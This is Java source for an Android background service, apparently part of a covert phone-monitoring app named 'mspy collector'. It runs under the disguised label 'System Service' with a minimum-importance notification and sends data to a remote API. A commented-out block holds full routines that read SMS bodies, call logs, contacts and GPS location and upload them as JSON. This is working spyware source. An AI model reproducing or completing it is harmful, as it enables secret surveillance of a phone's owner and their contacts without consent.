package com.mspy.collector.services;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Intent;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.os.IBinder;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.widget.Toast;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import com.google.gson.JsonArray;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.util.Timer;
import java.util.TimerTask;

public class CollectorService extends Service {
    private static final String CHANNEL_ID = "mspy_service";
    // ApiClient removido como field - será criado no Thread
    private Timer timer;
    
    @Override
    public void onCreate() {
        super.onCreate();
        try {
            Toast.makeText(this, "onCreate INICIO", Toast.LENGTH_SHORT).show();
            createNotificationChannel();
            Toast.makeText(this, "Canal criado OK", Toast.LENGTH_SHORT).show();
            // ApiClient removido do onCreate para evitar crash
            Toast.makeText(this, "Serviço inicializado OK", Toast.LENGTH_SHORT).show();
        } catch (Exception e) {
            Toast.makeText(this, "onCreate ERRO: " + e.getMessage(), Toast.LENGTH_LONG).show();
            throw e; // Re-throw para ver stack trace
        }
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        try {
            Toast.makeText(this, "onStartCommand INICIO", Toast.LENGTH_SHORT).show();
            
            Notification notification = new NotificationCompat.Builder(this, CHANNEL_ID)
                    .setContentTitle("System Service")
                    .setContentText("Serviço iniciado! (SEM coleta)")
                    .setSmallIcon(android.R.drawable.ic_menu_manage)
                    .build();
            startForeground(1, notification);
            
            Toast.makeText(this, "Notificação criada!", Toast.LENGTH_SHORT).show();
            
            // TESTE FINAL: ApiClient no Thread com catch detalhado
            new Thread(() -> {
                try {
                    Thread.sleep(3000);
                    Toast.makeText(this, "Criando ApiClient...", Toast.LENGTH_SHORT).show();
                    
                    // Tenta criar ApiClient
                    ApiClient client = new ApiClient(this);
                    Toast.makeText(this, "✓ ApiClient criado!", Toast.LENGTH_LONG).show();
                    
                    // Tenta enviar teste
                    JsonObject testData = new JsonObject();
                    testData.addProperty("test", "hello from thread");
                    
                    boolean sent = client.sendData("/data/test", testData);
                    
                    if (sent) {
                        Toast.makeText(this, "✓ Envio OK!", Toast.LENGTH_LONG).show();
                    } else {
                        Toast.makeText(this, "✗ Envio falhou (API)", Toast.LENGTH_LONG).show();
                    }
                } catch (Exception e) {
                    // Toast detalhado com classe do erro
                    Toast.makeText(this, "ERRO: " + e.getClass().getSimpleName() + ": " + e.getMessage(), Toast.LENGTH_LONG).show();
                }
            }).start();
            
            Toast.makeText(this, "Serviço OK (thread teste)", Toast.LENGTH_LONG).show();
            
        } catch (Exception e) {
            Toast.makeText(this, "onStartCommand ERRO: " + e.getMessage(), Toast.LENGTH_LONG).show();
            throw e;
        }
        
        return START_STICKY;
    }
    
    /*
    private void collectAndSend() {
        collectSms();
        collectCalls();
        collectContacts();
        collectLocation();
    }
    
    private void collectSms() {
        ContentResolver cr = getContentResolver();
        Cursor cursor = cr.query(Telephony.Sms.CONTENT_URI,
                new String[]{Telephony.Sms.ADDRESS, Telephony.Sms.BODY,
                        Telephony.Sms.DATE, Telephony.Sms.TYPE},
                null, null, Telephony.Sms.DATE + " DESC LIMIT 100");
        
        JsonArray messages = new JsonArray();
        if (cursor != null) {
            while (cursor.moveToNext()) {
                JsonObject msg = new JsonObject();
                msg.addProperty("phone", cursor.getString(0));
                msg.addProperty("body", cursor.getString(1));
                msg.addProperty("date", cursor.getLong(2));
                msg.addProperty("type", cursor.getInt(3) == 1 ? "received" : "sent");
                messages.add(msg);
            }
            cursor.close();
        }
        
        JsonObject payload = new JsonObject();
        payload.add("messages", messages);
        // apiClient.sendData("/data/sms", payload);
    }
    
    private void collectCalls() {
        ContentResolver cr = getContentResolver();
        Cursor cursor = cr.query(CallLog.Calls.CONTENT_URI,
                new String[]{CallLog.Calls.NUMBER, CallLog.Calls.DATE,
                        CallLog.Calls.DURATION, CallLog.Calls.TYPE},
                null, null, CallLog.Calls.DATE + " DESC LIMIT 50");
        
        JsonArray calls = new JsonArray();
        if (cursor != null) {
            while (cursor.moveToNext()) {
                JsonObject call = new JsonObject();
                call.addProperty("number", cursor.getString(0));
                call.addProperty("date", cursor.getLong(1));
                call.addProperty("duration", cursor.getLong(2));
                int type = cursor.getInt(3);
                call.addProperty("type", type == 1 ? "incoming" : type == 2 ? "outgoing" : "missed");
                calls.add(call);
            }
            cursor.close();
        }
        
        JsonObject payload = new JsonObject();
        payload.add("calls", calls);
        // apiClient.sendData("/data/calls", payload);
    }
    
    private void collectContacts() {
        ContentResolver cr = getContentResolver();
        Cursor cursor = cr.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                        ContactsContract.CommonDataKinds.Phone.NUMBER},
                null, null, null);
        
        JsonArray contacts = new JsonArray();
        if (cursor != null) {
            while (cursor.moveToNext()) {
                JsonObject contact = new JsonObject();
                contact.addProperty("name", cursor.getString(0));
                contact.addProperty("number", cursor.getString(1));
                contacts.add(contact);
            }
            cursor.close();
        }
        
        JsonObject payload = new JsonObject();
        payload.add("contacts", contacts);
        // apiClient.sendData("/data/contacts", payload);
    }
    
    private void collectLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            if (loc != null) {
                JsonObject payload = new JsonObject();
                payload.addProperty("lat", loc.getLatitude());
                payload.addProperty("lng", loc.getLongitude());
                payload.addProperty("accuracy", loc.getAccuracy());
                payload.addProperty("timestamp", loc.getTime());
                // apiClient.sendData("/data/location", payload);
            }
        } catch (SecurityException e) {
            e.printStackTrace();
        }
    }
    */
    
    private void createNotificationChannel() {
        NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID, "System Service", NotificationManager.IMPORTANCE_MIN);
        channel.setDescription("");
        NotificationManager nm = getSystemService(NotificationManager.class);
        nm.createNotificationChannel(channel);
    }
    
    @Override
    public void onDestroy() {
        if (timer != null) timer.cancel();
        super.onDestroy();
    }
    
    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }
}
